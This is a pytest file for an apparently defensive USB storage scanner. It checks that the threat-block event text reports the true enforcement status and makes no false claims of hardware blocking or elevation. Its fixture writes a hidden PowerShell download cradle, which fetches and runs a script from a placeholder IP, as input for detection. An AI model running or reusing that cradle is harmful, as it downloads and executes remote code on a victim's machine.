"""block_threat outcome text must reflect the real EnforcementStatus (no false privilege claims)."""

from __future__ import annotations

from pathlib import Path
from typing import Any

import pytest

from usb_analyzer.core.contracts import EnforcementStatus
from usb_analyzer.core.events import DeviceEvent, EventSeverity
from usb_analyzer.policy.models import PolicyDecision, PolicyMode
from usb_analyzer.storage_scanner.service import StorageScanService

PS_CRADLE = b"powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')\""
ELEVATION_MARKERS = ("Administrator",)


class _Sink:
    def __init__(self) -> None:
        self.events: list[DeviceEvent] = []

    def add(self, event: DeviceEvent) -> DeviceEvent:
        self.events.append(event)
        return event


class _FakePolicyEngine:
    mode = PolicyMode.ENFORCE

    def __init__(self, status: EnforcementStatus) -> None:
        self.status = status

    def block_threat(self, *, device_id: str, reason: str, threat_type: str, details: dict[str, Any]):  # type: ignore[no-untyped-def]
        decision = PolicyDecision(
            allowed=False,
            action="block",
            reason=reason,
            device_id=device_id,
            blocked_successfully=self.status == EnforcementStatus.BLOCKED_ACTIVE_PORT,
            enforcement_status=self.status.value,
        )
        event = DeviceEvent(
            device_id=device_id,
            source="policy-engine",
            severity=EventSeverity.CRITICAL,
            event_type="policy.threat_blocked",
            details={**details, "enforcement_status": self.status.value, "mode": "enforce"},
        )
        return decision, event


@pytest.mark.parametrize("status", [s for s in EnforcementStatus if not s.value.startswith("unblock")])
def test_block_outcome_text_matches_enforcement_status(tmp_path: Path, status: EnforcementStatus) -> None:
    (tmp_path / "run.ps1").write_bytes(PS_CRADLE)
    sink = _Sink()
    service = StorageScanService(sink, policy_engine=_FakePolicyEngine(status), max_workers=1)  # type: ignore[arg-type]
    try:
        service.scan_volume_now(r"USBSTOR\DISK\T", str(tmp_path))
    finally:
        service.close()
    block = next(e for e in sink.events if e.event_type == "policy.threat_blocked")
    assert block.details["enforcement_status"] == status.value
    text = f'{block.details["action_taken"]} {block.details["summary"]}'
    mentions_elevation = any(marker in text for marker in ELEVATION_MARKERS)
    assert mentions_elevation is (status == EnforcementStatus.BLOCK_REQUIRES_ELEVATION)
    if status == EnforcementStatus.BLOCKED_ACTIVE_PORT:
        assert "disabled" in text.lower()
    else:
        assert "Hardware Blocked" not in block.details["action_taken"]
